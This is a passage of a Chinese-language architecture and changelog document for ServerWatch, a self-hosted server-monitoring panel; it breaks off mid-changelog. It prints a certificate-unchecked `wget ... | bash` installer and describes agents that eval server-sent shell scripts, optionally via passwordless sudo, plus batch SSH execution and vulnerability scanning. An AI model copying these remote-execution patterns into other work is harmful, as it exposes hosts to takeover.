# ServerWatch 项目全景文档

> 本文档用于记录 **ServerWatch**（云探针/分布式服务器状态监控系统）的整体架构、模块分工、通信协议、部署运维及后续开发记录，方便项目维护、交接与无缝迁移。

---

## 1. 项目简介 (Overview)
- **项目名称**：ServerWatch
- **定位**：企业级高并发云探针与多��务器性能状态监控面板。
- **架构模式**：B/S 管理端 + Agent 客户端轻量汇报模型。
- **主要特性**：
  - **前后端分离**：现代化 React 18 + Vite + Tailwind CSS + shadcn/ui 控制台 + 后端 Node.js (Koa2) + 客户端 Shell 自动化探针脚本。
  - **无依赖 Agent**：客户端仅依赖 Linux 原生命令（`bash`, `cron`, `curl`/`wget`, `procfs`），零侵入、无额外重量级守护进程。
  - **纯净 WebAssembly SQLite 存储**：服务端采用 `sql.js` (WebAssembly SQLite)，零 C++ 原生库依赖，彻底杜绝各 Linux 发行版下的符号兼容崩溃问题，并实现微秒级读写与异步节流落盘。
  - **高性能前端看板**：列表页采用轻量 CSS 进度条（CPU/内存/磁盘三维呈现），消除数百个 Canvas 实例开销；支持明暗主题切换、国旗归属地展示、访客脱敏模式与快捷编辑模式。
  - **静态单二进制打包**：支持通过 `pkg` 编译为单一可执行文件（Linux x64 / Linux ARM64 / Win x64），单文件内嵌全套前端产物、Shell 探针与 SQLite WASM 二进制。

---

## 2. 技术栈架构 (Tech Stack)

### 2.1 后端服务 (`server/`)
- **运行环境**：Node.js (Koa2 框架)
- **路由 & 控制器**：`koa-router`
- **身份鉴权**：JWT (`jsonwebtoken`) + Header `Authorization` 认证中间件
- **持久化数据库**：`SQLite` (基于 `sql.js` WebAssembly 纯净架构，零 C++ 原生动态库依赖)
  - 数据库文件：`server/serverwatch.db`
  - 内存极速读写 + 异步节流持久化落盘，彻底规避 N-API C++ 动态链接库在各 Linux 发行版（glibc/musl/Debian/CentOS）下的兼容崩溃问题。
  - 表结构：`nodes`（节点元数据与最新快照）与 `node_history`（时序监控历史），自动索引并实现 7 天 (10080点) FIFO 滑动窗口历史归档。
- **配置管理**：`server/config.js`，支持动态端口重载并持久化到本地 `config.json`（首次启动自动生成安全随机密码与动态 32 位 JWT 密钥）
- **打包工具**：`esbuild` + `pkg`（构建输出真正 100% 独立单文件 Linux / Windows 可执行程序）

### 2.2 前端控制台 (`src/`)
- **框架**：React 18 + Vite 5 + React Router v6
- **UI 主题与样式体系**：Tailwind CSS (shadcn/ui 暗黑/明亮双模设计规范) + Lucide-React 图标库
- **图表系统**：Chart.js 4.x + `react-chartjs-2`（详情页展示 CPU、内存/Swap、磁盘 IO、系统负载与网络吞吐 5 大折线图，支持 1h/6h/24h/7d 真实 SQLite 历史回溯与智能降采样）
- **构建工具**：Vite 5 (极速 HMR 与模块化构建)
- **产物目录**：`server/static/` (编译后直接内嵌至服务端单文件程序中)

### 2.3 客户端 Agent 探针 (`server/shell/`)
- **`install.sh`**：一键安装脚本（创建专属禁止登录 `monitor` 用户，限制在沙箱 `crontab` 中运行）。
- **`agent.sh`**：定时探针脚本。采集系统 uptime、会话数、进程列表、句柄数、系统内核/架构、CPU/内存/Swap/磁盘/连接数/网卡流量及 CPU/IO Load，Base64 编码后 POST 上报服务端。
- **`uninstall.sh`**：一键卸载脚本。清理 `/home/monitor/.serverwatch` 目录及 crontab 定时任务，并触发服务端节点标记离线。

---

## 3. 目录结构说明 (Directory Structure)

```text
ServerWatch/
├── LICENSE
├── README.md
├── project.md                    # 本文档：项目全景架构、接口规范与演进日志
├── assets/                       # 媒体与演示资产 (demo.mp4)
├── server/                       # 服务端代码 (Koa2 + WebAssembly SQLite)
│   ├── app.js                    # 服务端主入口，加载中间件与路由
│   ├── config.js                 # 系统全局配置（端口、账号密码管理）
│   ├── serverwatch.db            # SQLite 持久化数据库
│   ├── package.json              # 后端依赖与打包脚本
���   ├── static_assets.js          # 内嵌静态前端与 WASM 二进制映射文件
│   ├── build_assets.js           # 静态资产打包与 LF 换行符清洗脚本
│   ├── controllers/              # 业务控制器
│   │   ├── account.js            # 账号与登录管理、系统全局设置 (防爆破)
│   │   ├── client.js             # 探针安装、卸载、探针脚本下发、数据上报与嗅探推送分流
│   │   ├── discover.js           # 自动发现中心 (嗅探列表/认领/忽略/密钥重置)
│   │   ├── home.js               # 首页及 SPA 客户端路由托管处理
│   │   └── node.js               # 探针节点增删改查及快照/历史数据管理
│   ├── middleware/               # 中间件 (JWT 鉴权 koa-auth)
│   ├── models/                   # 数据持久化模型
│   │   ├── account.js            # 账号模型
│   │   └── node.js               # 基于 SQLite 的节点与指标历史模型
│   ├── routers/                  # 路由定义
│   │   ├── api.js                # 管理后台 API (/api/nodes, /api/node/*, /api/setting)
│   │   ├── client.js             # 客户端通信路由 (/client/install, /client/agent, /client/update 等)
│   │   ├── home.js               # SPA 静态路由分发
│   │   ├── index.js              # 路由��总与鉴权拦截
│   │   └── signin.js             # 登录路由
│   ├── shell/                    # 探针客户端 Shell 脚本模板
│   │   ├── agent.sh              # 性能指标采集与上报脚本 (monitor 权限沙箱，支持嗅探/托管双通道)
│   │   ├── install.sh            # 客户端自动化安装脚本 (创建 monitor 用户)
│   │   └── uninstall.sh          # 客户端清理卸载脚本
│   └── utils/                    # 工具类库 (service.js 服务管理, ssl.js 证书自动化)
└── src/                          # 前端控制台源码 (React 18 + Vite + Tailwind + shadcn/ui)
    ├── index.html                # SPA 入口 HTML 模板
    ├── vite.config.js            # Vite 构建与开发代理配置
    ├── tailwind.config.js        # Tailwind CSS 与 shadcn 调色板
    ├── package.json              # 前端现代化依赖
    └── src/
        ├── main.jsx              # React 根挂载入口
        ├── App.jsx               # 路由表配置与鉴权守卫
        ├── index.css             # 全局暗黑/明亮双模样式体系与 Tailwind 指令
        ├── components/           # 布局与通用组件 (Layout, CountryFlag 等)
        ├── lib/                  # 工具库 (Axios 拦截器、字节与时间格式化)
        └── pages/                # 页面组件
            ├── ServerList.jsx    # 节点监控看板 (网格/表格切换、模糊搜索、CPU/内存/磁盘三维进度条、国旗、快捷编辑)
            ├── ServerDetail.jsx  # 单机详情监控 (1h/6h/24h/7d 历史折线图、硬件概况、活跃进程快照、一键对接)
            ├── ServerCreate.jsx  # 添加监控节点
            ├── ServerEdit.jsx    # 修改节点策略
            ├── ServerRemove.jsx  # 移除与卸载节点
            ├── Discover.jsx      # 自动发现中心 (嗅探接入配置、待认领列表、认领弹窗)
            ├── Setting.jsx       # 系统账户、访客模式与端口配置
            └── SignIn.jsx        # 管理员登录界面
```

---

## 4. 通信流程与核心接口 (Architecture & API)

### 4.1 节点接入生命周期
1. **创建节点**：在 Web 端点击创建，后端生成唯一 `id` (使用 `shortid`)，生成专属安装指令：
   ```bash
   wget --no-check-certificate -qO- http://<HOST>:<PORT>/client/install/<TOKEN> | bash
   ```
2. **自动化安装与安全沙箱**：
   - 目标机执行 `install.sh`，自动创建 `monitor` 独立用户 (`/usr/sbin/nologin`)。
   - 探针脚本安装至 `/home/monitor/.serverwatch` 并配置 `crontab -u monitor` 调度周期���
3. **指标定时采集与上报**：
   - `cron` 触发 `agent.sh` 读取 `/proc`、`sysfs` 及 `ss`/`ip` 命令数据。
   - 数据通过 Base64 编码打包，POST 发送到服务端 `/client/update`。
4. **状态与历史存储**：
   - 服务端解析指标并更新最新 `snapshot`。
   - 默认开启历史入库，每 60 秒将快照写入 SQLite `node_history` 表（最多保留 10080 条，即完整 7 天数据）。

### 4.2 核心管理接口
- `POST /api/signin`：用户登录获取 JWT Token (集成 IP 防暴力破解机制)。
- `GET /api/info`：获取系统公开信息（访客模式开启状态）。
- `GET /api/nodes`：获取节点列表（访客自动脱敏，管理员展示完整数据）。
- `GET /api/node/:id`：获取节点详细信息及时序历史（支持 range=1h/6h/24h/7d 参数）。
- `GET /api/node/:id/latest`：获取最新实时快照。
- `POST /api/node/create`：创建新监控节点。
- `POST /api/node/:id`：更新节点配置。
- `POST /api/node/:id/remove`：彻底删除节点。
- `GET /client/remove/:id`：探针卸载安全标记离线。
- `POST /client/push/:key`（别名 `POST /api/server/push/:key`）：嗅探推送通道，凭全局嗅探密钥免 Token 上报，服务端按源 IP 自动归档分流。
- `GET /api/discover`：自动发现中心总览（嗅探密钥、接入地址、批量安装命令、待认领节点列表）。
- `POST /api/discover/claim`：认领待发现节点（设置名称/位置/采样参数，可选 sync_token 自动同步专属密钥）。
- `POST /api/discover/remove`：忽略待认领的嗅探节点。
- `POST /api/discover/ban`：封禁来源 IP (移除其待认领节点并禁止嗅探通道再接入)。
- `POST /api/discover/unban`：解除 IP 封禁。
- `POST /api/discover/regenerate`：重置嗅探密钥（旧密钥立即失效）。
- `GET /api/setting` / `POST /api/setting`：系统账号、密码、访客模式开关与运行端口配置。

### 4.3 自动发现 (嗅探接入) 工作流
1. **批量部署**：管理员在「自动发现中心」复制嗅探安装命令，批量在任意多台服务器执行（无需预先创建节点）。
2. **免 Token 推送**：探针以 `DISCOVER <嗅探密钥>` 模式运行，定时将指标 POST 至 `/client/push/<key>`。
3. **IP 归档分流**：服务端按源 IP（socket 直连优先，反代场景采信 X-Forwarded-For）匹配：
   - 全新 IP → 自动登记为「待认领」嗅探节点（仅保留实时快照，不写历史）；
   - 已待认领 → 刷新快照与在线状态；
   - 已认领 (`push_source=1`) → 完整入库并按 `record_interval` 归档时序。
4. **认领与密钥同步**：认领时若开启 `sync_token`，推送响应将下发正式专属 Token（`TOKEN <id>`），探针自动原子换写本地 token.log 并无缝切换到 `/client/update` 托管通道；若不开启，则保持纯推送分流模式。
5. **密钥轮换**：支持随时重置嗅探密钥，旧密钥立即失效，需重新部署探针。
6. **生命周期与防滥用**：待认领嗅探节点仅保留 7 天 (服务端每 10 分钟巡检一次)，超时未认领自动清理，并自动封禁其来源 IP (banned_ips 表持久化)；管理员可手动封禁/解封，封禁 IP 的嗅探安装、脚本下发与推送上报全部返回 403。

---

## 5. 快速启动与部署指南 (Deployment)

### 5.1 服务端命令行运维管理 (CLI 控制)
单文件程序内置完整的守护进程与 systemd 服务生命周期管理工具，支持以下常用运维指令：

```bash
# 赋予执行权限
chmod +x serverwatch-linux

# 1. 启动服务 (后台运行)
./serverwatch-linux start

# 2. 停止服务
./serverwatch-linux stop

# 3. 重启服务
./serverwatch-linux restart

# 4. 查看当前运行状态与进程 PID
./serverwatch-linux status

# 5. 安装并开启开机自启 (systemd enabled)
./serverwatch-linux enable

# 6. 关闭开机自启
./serverwatch-linux disable

# 7. 一键签发 Let's Encrypt 域名 SSL 并启用 HTTPS 访问
./serverwatch-linux ssl <your-domain.com> start

# 8. 前台直接运行 (用于调试或 Docker/Systemd 容器环境)
./serverwatch-linux run
```

---

## 6. 项目演进与修改记录 (Changelog)

- **2026-08-29 ~ 2026-08-30 (全栈重构与企业级增强演进)**：
  1. **前端 UI 重构**：全量升级为 React 18 + Vite + Tailwind CSS + shadcn/ui 风格，支持深色/浅色一键切换。
  2. **100+ 节点极限性能优化**：移除数百个 Canvas 实例，升级为纯 CSS 硬件加速指标进度条（CPU/内存/磁盘）。
  3. **SQLite 存储升级**：重构为纯净 WebAssembly SQLite (`sql.js`)，零 C++ 动态库依赖，支持 7 天历史时序自动入库。
  4. **时序历史多时间跨度查看**：单机详情页支持 1小时 / 6小时 / 24小时 / 7天 灵活切换，支持前端智能降采样。
  5. **服务运维与自启控制 (CLI)**：单文件程序支持 `start` / `stop` / `restart` / `status` / `enable` / `disable`，自动化管理 systemd 服务与开机自启动。
  6. **安全与防滥用加固**：路由公开展示序号与底层对接 Token 全链路解耦；访客模式隐藏未安装节点与安装命令，敏感 IP 掩码脱敏，隐藏活跃进程；首次启动随机生成强密码与动态 32 位 JWT 密钥；登录接口 IP 防爆破锁机制。
  7. **自动化 Let's Encrypt SSL 与域名 HTTPS**：支持 `./serverwatch-linux ssl <domain> start` 自动化 DNS 预校验、ECC 证书签发、51221 端口 HTTPS 切换与 60 天自动续期。
  8. **安全沙箱隔离探针**：探针安装逻辑升级为自动创建禁止登录独立用户 `monitor` (`nologin`)，探针与数据上报限制在独立沙箱 crontab 运行。
  9. **多平台单文件二进制发布**：成功构建并发布 Linux x64 (`serverwatch-linux`)、Linux ARM64 (`serverwatch-linux-arm64`) 与 Windows x64 (`serverwatch-win-x64.exe`)。
  10. **高清演示视频入库与发布**：将系统演示视频集成至 `assets/demo.mp4`，在 `README.md` 中嵌入展示，并发布至 GitHub Release v2.0.6 资产列表。
  11. **自动发现中心 (零接触嗅探接入)**：新增全局嗅探密钥与 `/client/push/:key` 免 Token 推送通道；批量执行一条安装命令即可让任意多台服务器按源 IP 自动归档到发现列表；支持认领设置参数、可选专属密钥自动同步（探针自动换发 Token 无缝切换托管通道）或纯推送 IP 分流模式；agent.sh 升级为嗅探/托管双通道架构并采集主机名；管理员侧提供发现列表、认领弹窗、忽略与密钥重置；端到端联调 38 项断言全部通过。
  12. **嗅探节点生命周期与来源 IP 封禁**：待认领服务器 7 天无人认领自动消失并封禁来源 IP；新增 banned_ips 持久化封禁体系、手动封禁/解封接口与管理端封禁列表卡片，嗅探安装/脚本下发/推送三通道全量拦截封禁 IP；巡检幂等且不影响已认领节点。
  13. **SPA 通配路由与深层页面直接刷新修复**：后端 Koa 显式注册 `/discover` 并新增通配正则兜底 `^(?!/(api|client)/).*$`，彻底解决未匹配前端深层路由在浏览器直接刷新 (F5) 时报 404 Not Found 的问题。
  14. **详情页 28x 加速与 shadcn 脉冲骨架屏**：服务端重构 `getNodeById(id, range)`，利用 `(node_id, timestamp)` 联合索引仅检索对应时间窗口记录；时序指标智能裁剪，剥离冗余大字段，传输体积从 10MB 压缩至 30KB；前端引入 shadcn/ui 脉冲微光骨架屏 (Skeleton)，消除居中转圈，首屏感知耗时降至 0.1s。
  15. **探针跨平台兼容性与账号永不过期加固**：探针保留系统原有 `$PATH`，解决特殊/精简环境下工具链寻址遗漏；`/proc/stat` 加入数组越界默认值容错；安装脚本显式配置 `chage -E -1 -M 99999 monitor` 确保账号永不过期；修复 crontab 间隔生成时第 12 行缺少分号的语法问题。
  16. **CLI 守护进程与 Systemd 模块寻址修复**：解决 `pkg` 单文件二进制在 `spawn` 守护进程时因解析 `run` 参数导致 `Cannot find module '/root/run'` 的报错，统一传递 Node.js 原生内置 `__filename` 虚拟快照绝对路径，并在 `app.js` 中规范化参数路由。
  17. **自动化部署流水线建立**：固化每次代码提交自动执行全平台构建 -> GitHub 仓库推送 -> Release 资产热更新 -> 远程服务器 (`/root/monitor`) SSH 自动化部署与 Systemd 重启全流程。
  18. **机器上下线告警通知 (Telegram & SMTP)**：系统设置中心新增上下线告警通知选项卡，完美复刻现代化 shadcn 选项卡布局；支持防抖判定（连续失败阈值、累计断线时长阈值、静默防刷屏冷却）；支持 Telegram Bot 即时消息与 SMTP 邮件多收件人批量推送；提供一键发送测试消息/邮件连通性诊断；服务端守护进程每 10 秒高频巡检并智能分发下线告警与上线恢复通知。
  19. **SSH 批量运维中心 (命令下发 + 文件分发)**：`nodes` 表平滑新增 `ssh_port` / `ssh_user` / `ssh_password` / `ssh_key` 四列；节点创建/编辑页支持录入 SSH 凭据（列表与详情接口仅返回 `ssh_ready` 与端口/用户名，绝不返回密码/私钥，访客模式完全隐藏）；新增 `server/utils/ssh.js`（ssh2 连接、命令执行、SFTP 上传、递归建目录、远端大小回读校验）与 `server/controllers/batch.js`；提供 `/api/batch/exec`、`/api/batch/exec/stream`、`/api/batch/upload`、`/api/batch/upload/stream` 四个管理员专属接口，默认 8 并发、命令超时 0~3600s 可调、SSE 逐台实时回传并支持客户端断开自动中断；前端 `BatchCommandModal` 支持地区/在线筛选、全选/仅选在线、快捷命令预设、自定义 Shell、拖拽上传文件（≤32MB）、远端目录/文件名/权限配置、进度统计、结果搜索与 CSV 导出。已验证：本地模拟 SSH/SFTP 服务端上命令成功/超时/非零退出、1MB 文件 SHA256 一致、路径穿越拒绝、无 Token 拦截；pkg 打包的 Windows 单文件二进制内 ssh2 运行正常。
  20. **批量运维双通道 (SSH + 探针任务通道)**：在 SSH 直连之外新增探针侧任务通道，兼容原有「一键安装脚本 + cron 心跳上报」模型，无需开放任何入站端口。`nodes` 快照记录 `agent_version`；新增 `node_tasks` / `task_files` 表与 `server/models/task.js`；`/client/update` 心跳响应在有待执行任务时返回以 `#SERVERWATCH-TASK` 开头的 Shell 脚本，探针 `eval` 执行后 POST 到 `/client/task/:token/result`，文件任务由探针凭随机 token 从 `/client/taskfile/:token` 下载；批量接口新增 `transport` 参数（auto/ssh/agent），auto 时有 SSH 凭据优先 SSH、否则走探针，前端显示 SSH/AGENT 通道标识与节点能力徽章；探针 `agent.sh` 升级至 v2，携带 `ver=2`、支持任务执行与每 5 分钟自更新（`GET /client/agent/:id` 热替换）；旧版探针在界面提示重新执行一键安装命令。已验证：模拟心跳取到任务脚本并执行命令回传成功、22 字节文件经探针通道落盘且大小校验通过、旧版探针/仅 SSH 模式/无通道三类错误提示正确、浏览器端全流程成功并显示 AGENT 标识。
  21. **文件下发后置部署命令**：文件下发新增可选「上传成功后执行命令」与独立命令超时。SSH 通道由 `sshUploadExecHandle` 在同一任务内先 SFTP 上传、成功后再 SSH 执行；探针通道把命令内嵌进同一个上传任务脚本，仅在文件落盘并校验大小后执行。上传失败（下载失败/写盘失败）时直接返回错误并跳过命令，不产生任何后续操作；上传成功但命令非零退出/超时则单独返回退出码或超时状态，输出同时保留上传结果与命令输出。已验证：成功链路输出「已上传 N 字节 + [部署命令] 结果」、破坏文件 URL 后命令未执行且返回「文件上传失败」、命令 `exit 7` 返回「命令退出码 7」。
  22. **探针 sudo 任务模式 + 5GB 分片文件下发**：自动发现中心新增「探针运行用户」与「sudo 任务模式」配置，安装命令动态追加 `-s -- --user <name> --sudo`；`install.sh` 支持自定义用户（保留其已有 crontab 与密码状态、不强制 nologin），写入 `sudo.mode` 标记并校验 NOPASSWD sudo；`agent.sh` 升级 v3，检测标记后所有任务通过 `sudo -n` 执行，并在心跳中上报 `ver` / `sudo` 供界面显示「探针 v3 · sudo 任务通道（root）」。文件下发升级为分片上传（`/api/batch/file/init|chunk|finish`，原始 octet-stream 顺序写盘，单文件上限 5GB，支持断点偏移校验 409 与残留分片清理），SSH 通道改用 `fastPut` 流式传输避免大文件占内存；后续命令自动注入 `file='<远端路径>'; export file;`，用户可直接用 `$file` 编写自动化脚本，界面展示上传后完整路径与 5GB 限制。已验证：1MB 文件 4 分片上传 SHA256 完全一致、错误偏移返回 409、file_token 下发探针并落盘、`$file` 变量与 sudo 前缀在任务脚本中正确生效、Discover 页面生成 `--user debian --sudo` 命令。
  23. **一键巡检报告与每日自动巡检**：新增 `inspection_reports` 表与 `server/models/inspection.js`、`server/controllers/inspection.js`；巡检脚本通过 SSH（有凭据）或探针心跳任务通道（无凭据、探针 v2+）下发到所有已安装节点，采集 CPU 使用率/负载、内存/Swap、磁盘/inode、监听端口、Top 进程、失败 systemd 服务、NTP、SSH root 登录与 UID0 用户等；按内存/磁盘 80%/90%、负载超核、失败服务等阈值自动判定 正常/警告/异常，生成自包含 HTML 报告（汇总卡片 + 每节点指标条/磁盘表/端口/Top 进程/告警），落盘 `reports/` 并永久保存（不自动清理）；提供 `/api/inspection/overview|run|schedule|report/:id/download` 与删除接口，前端新增「巡检报告」页面（一键巡检、每日定时 HH:MM、历史列表、在线查看/下载/删除）；服务端每 30 秒检查定时任务，重启后自动补跑当天未执行巡检并清理中断状态。已在绿云 lv10 实测：探针通道巡检 1 节点生成 8.6KB HTML，CPU/内存/Swap/磁盘/端口/进程/失败服务均正确解析，手动与每日定时两种触发均成功。
  24. **Web 终端（SSH / 探针双模式）**：巡检面板新增「节点连接」区，每台已接入节点可直接打开终端。后端新增 `server/utils/terminal.js`（ws + ssh2）：`POST /api/terminal/ticket` 由管理员申请 60 秒一次性票据，WebSocket `/api/terminal/ws?ticket=` 鉴权后建立会话；SSH 模式通过 ssh2 `shell()` 提供完整交互式 Shell（支持 pty 尺寸变更、vim/top），探针模式通过 `node_tasks` 逐条执行命令并保持 `cd` 工作目录（monitor 或 sudo 权限）；30 分钟空闲 / 2 小时上限自动断开，心跳保活与票据定时清理。前端新增 `TerminalModal.jsx`（xterm.js + fit addon，SSH 走 WebSocket JSON 输入/输出/resize，探针模式本地行编辑 + 回车提交 + 结果回显），巡检页增加节点能力徽章与两种连接按钮。巡检报告改为永久保存（移除 30 份自动清理），列表接口最多返回 5000 条。已验证：本地 mock SSH 服务与模拟探针下两种终端均端到端通过，浏览器中 SSH 终端输入回显、探针控制台命令输出均正常。
  25. **内网安装卡顿治理**：排查探针安装链路后确认主要阻塞点为 apt/yum 依赖安装无超时、`myip.ipip.net`/`ipinfo.io` 外网归属查询、agent 脚本 wget 下载无超时（默认可等 900 秒），以及探针心跳 20 秒超时叠加 5 秒 cron 导致进程重叠。修复：install.sh 依赖安装统一 `timeout 60` + 包管理器 5 秒网络超时，外网元数据查询限制 4 秒并新增 `--skip-meta`（自动发现中心新增「内网模式」勾选），agent 下载改为 curl 优先（30 秒上限）+ wget 兜底（`-T 30 -t 1`），下载内容校验 `AGENT_VERSION`；agent.sh 心跳/自更新超时降为 8 秒、发现通道 10 秒，并增加 flock 单实例锁（无 flock 时 mkdir 锁 + 2 分钟陈旧清理）；所有生成的安装命令统一加 `wget -T 30 -t 1`。绿云 lv10 实测：`--skip-meta` 安装 0.12 秒，默认（含外网元数据）0.71 秒；不可达心跳地址单实例 3.3 秒退出，双实例并发仍 3.3 秒（锁生效）。
  26. **一键认领全部 + 表格排序**：自动发现中心新增「一键认领全部」按钮与「以 IP 作为名称」勾选（默认使用主机名），后端新增 `POST /api/discover/claim-all`，复用 `claimPending()` 批量把待认领节点转为正式节点并默认开启密钥同步；单台认领弹窗也增加「使用 IP 作为服务名」勾选，勾选即把名称填为 IP、取消恢复主机名。服务器清单表格视图新增列排序：主机 / 归属 / IP 分别可点击排序（IP 按数值分段比较），CPU / 内存 / 磁盘 / 负载 / 实时速率按数值排序，再次点击切换升降序，表头显示方向图标；排序同时作用于网格视图。已实测：两台待认领节点用 IP 模式认领后名称为 10.0.0.11/10.0.0.12，推送节点用默认模式认领后名称为 pushed-host；表格按 IP 升序为 10.0.0.1/10.0.0.2/10.0.0.11/10.0.0.12/10.9.9.9，按 CPU 升序为 0/0/0/10/90。
  27. **新建节点快速批量添加**：新建节点页新增「快速添加」弹窗，支持多行粘贴 `IP:端口:用户名:密码`（端口/用户名可省略，默认 22/root；IPv6 用 `[addr]:port:user:pass`；`#` 开头为注释）；提供独立 SSH 私钥输入框，密码留空时自动附加私钥、密码优先；后端新增 `POST /api/node/batch-create`，逐台校验 IP、端口与重复 IP（已存在或待认领均跳过），节点默认以 IP 命名并写入 SSH 凭据，单次上限 200 台；`/api/node/create` 也支持直接传入 IP。前端创建成功后单台跳转详情页、多台跳转服务器列表。已验证：密码节点、私钥节点、重复 IP 跳过三种情况均正确，界面快速添加 2 台后节点凭据与端口正确落库。
  28. **登录页精简**：移除登录页副标题「企业级分布式服务器实时监控平台」与页脚「凭据保存在服务端 config.json 中」，用户名输入框 placeholder 由 `admin` 改为「请输入用户名」，表单增加 `autoComplete="off"` 避免浏览器自动回填管理员账号；页面仅保留 Logo、ServerWatch 标题与登录表单。
  29. **巡检误报过滤（binfmt_misc 等系统级挂载）**：巡检采集到的 `systemctl --failed` 中，`proc-sys-fs-binfmt_misc.mount` / `.automount`、`sys-kernel-config.mount`、`sys-kernel-debug.mount`、`dev-hugepages.mount`、`dev-mqueue.mount`、`systemd-binfmt.service` 属于 LXC/OpenVZ 容器或内核未启用 binfmt_misc 时的常见无害失败，原先被统一计为「N 个 systemd 服务失败」警告。现新增 `BENIGN_FAILED_UNITS` 白名单与 `splitFailedUnits()`：仅非白名单单元触发警告，白名单单元在报告底部以「已忽略的系统级挂载/服务（通常无害）」单独展示，并对 binfmt_misc 给出成因说明与 `systemctl reset-failed` 清除命令。单测验证：仅 binfmt_misc 时状态为 ok、无警告；与 logrotate.service 混合时只警告 logrotate。绿云 lv10 重新巡检确认原有 logrotate 告警仍正常保留。
  30. **巡检自定义忽略服务清单**：`config.json` 的 `inspection` 新增 `ignore_units` 数组；巡检页「每日自动巡检」卡片新增「忽略服务清单」按钮与弹窗，每行一个 systemd unit，支持 `*` 通配符（如 `*.mount`、`apt-daily*.service`），保存到 `POST /api/inspection/ignore`（去重、单条 ≤128 字符、最多 200 条）。巡检判定新增 `isUserIgnored()`：命中忽略清单的失败单元不计入告警，报告中单独显示「已按忽略清单忽略: ...」，与内置 `BENIGN_FAILED_UNITS` 白名单相互独立；`/api/inspection/schedule` 保存定时设置时会保留忽略清单，`overview` 一并返回。实测：配置 `logrotate.service` 后重新巡检，报告状态不再因 logrotate 告警，仅保留 SSH root 登录提示，并显示「已按忽略清单忽略: logrotate.service」；清空清单后配置恢复为空。
  31. **巡检报告一键打包下载与列表分页**：后端新增 `GET /api/inspection/reports/download-all`，使用 `adm-zip` 将全部 ready 状态的报告打包为 ZIP（附 `reports-index.txt`：生成时间/触发方式/节点数/文件名），单次最多 5000 份；前端历史报告卡片新增「下载全部」按钮（鉴权 blob 下载），报告列表改为每页 100 条客户端分页，超过 100 份显示首页/上一页/下一页/末页与「第 X / Y 页 · 共 N 份」统计。已实测：105 份报告时第 1 页 100 行、第 2 页 5 行；ZIP 共 106 个条目（105 报告 + 索引），绿云 lv10 上 5 份报告打包下载正常。
  32. **批量命令弹窗 IP 排序与节点信息展示**：服务器选择区新增排序下拉，默认「IP 升序」，可切换 IP 降序 / 名称升序 / 默认顺序；IPv4 按数值分段比较（1.1.1.1 < 2.2.2.2 < 10.0.0.11），未上报 IP 的节点始终排在最后，IPv6/域名按字符串比较；节点卡片改为两行展示，第一行名称、第二行直接显示 IP 与节点编号，便于按 IP 快速定位。实测 4 个节点：IP 升序为 1.1.1.1/2.2.2.2/10.0.0.11/未上报 IP，降序反向且空 IP 仍置底。
  33. **在线漏洞扫描 + 每日定时报告**：集成 sbscan v1.9.1（Spring Boot/Swagger/Actuator 未授权、Druid/Eureka/Nacos、主机软件版本漏洞），新增 `vuln_reports` 表、`server/models/vuln.js`、`server/controllers/vulnscan.js`；配置 `vulnscan.{enabled,time,binary_path,default_ports}`，支持自动探测 `./sbscan`、`/root/sbscan` 等路径；扫描参数支持 targets（留空=所有已接入节点 IP，支持 CIDR/IP 段）、端口、only、prefix、host_header、no_discover；服务端 spawn 扫描器输出 JSON，解析 `summary`/`hosts[].services[].findings[]` 后生成自包含 HTML（分级、URL、证据、修复、CVE），永久保存、ZIP 打包下载、100 条/页分页；每日定时巡检由 `tickSchedule` 每 30 秒检查，服务重启清理中断状态。已验证：本地 mock Spring 服务扫出 high 3/medium 1（Actuator 根/env、Swagger 文档/UI），绿云 lv10 放置 `/root/sbscan` 后扫描 127.0.0.1 正常出报告。
  34. **标准 MCP 服务**：新增 `POST /mcp` / `POST /api/mcp` JSON-RPC 2.0 端点（`server/controllers/mcp.js`），支持 initialize/tools/list/tools/call/ping 与 batch 请求；配置新增 `mcp_key`（32 位随机，config.save 保留），鉴权支持 Bearer / X-MCP-Key / ?key=；提供 list_nodes、get_node、exec_command、batch_exec（自动 SSH/探针通道，6 并发）、run_inspection/list_inspection_reports、run_vulnerability_scan/list_vulnerability_reports、get_report（HTML 最多 200KB）；设置页「常规与安全」新增 MCP 端点与 Key 的显示/复制卡片。已实测绿云 lv10：initialize/tools/list/list_nodes/get_report/run_vulnerability_scan 正常，错误 Key 返回 401。
  35. **漏洞扫描目标选择器（服务器清单 + 手动输入，定时任务可固定清单）**：`vulnscan` 配置新增 `targets: []`，用于持久化每日定时扫描的目标清单；`GET /api/vulnscan/overview` 额外返回 `servers`（id/label/ip/online/installed，含未接入节点）；`POST /api/vulnscan/settings` 接收并校验 `targets`（数组或字符串，去重，单次上限由 64 提高到 256），`tickSchedule` 改为把 `cfg.targets` 传给 `startJob`，留空仍回退到全部已接入节点 IP。前端 `Vulnerability.jsx` 新增 `TargetSelector`：服务器弹窗支持名称/IP 搜索、全选当前、清空、在线状态点与「未接入」标记，勾选结果以 chip 展示并可单个移除；勾选与手动输入的 IP/CIDR/域名自动合并去重。手动扫描区与「定时扫描目标」设置区共用该组件，定时目标保存后刷新页面仍回显。实测绿云 lv10：弹窗正确列出 `lv10-local 173.249.204.248`，手动扫描勾选后生成报告目标为 `173.249.204.248`；设置区勾选并保存后 `/root/config.json` 的 `vulnscan.targets` 为 `["173.249.204.248"]`；把定时时间临时设为当前分钟，40 秒后成功生成 `trigger=scheduled`、`target=173.249.204.248`、`status=ready` 的报告，确认定时任务读取持久化清单，随后恢复 `enabled=false / 04:00`。部署备份 `/root/serverwatch-linux.bak_20261212101725`，新二进制 md5 x64 `b113bed0fa4251b2c0bd071efbb8ab75` / arm64 `b995636e9c89ab6972d7e73c4eff2fb1`。
  36. **节点本机软件漏洞检测（sbscan --host-scan，600+ 规则）**：定位到原实现的漏检根因——sbscan 的主机软件规则只在「运行扫描器的本机目标」或 `--host-scan` 模式生效，面板之前把远端节点 IP 交给面板主机扫描，因此只得到网络/Web 端口结果；同时 `flattenFindings` 只解析 `hosts[].services[].findings[]`，没有合并 `host_scan.findings`。修复分两层：① 解析面板本机报告里的 `host_scan`，把 `product/vuln_name/severity/evidence/matched_version/cve/fix_hint` 映射为统一 finding，并与网络结果合并统计；② 对匹配到节点清单的目标，在节点本机执行 `sbscan --host-scan`：SSH 节点走 `ssh2` SFTP 下发 + exec，探针节点走 `node_tasks` 的 upload/exec 任务（任务文件 7MB，上传成功即清理），节点端结果 gzip+base64 回传后解析；二进制按 amd64/arm64 自动选择并缓存到 `/tmp/.serverwatch/sbscan`，单节点超时 240s、并发 6、总时长 15min。配置新增 `vulnscan.host_scan`（默认 true）、`host_binary_amd64/arm64`；设置页新增「节点本机软件漏洞检测」开关与说明；MCP 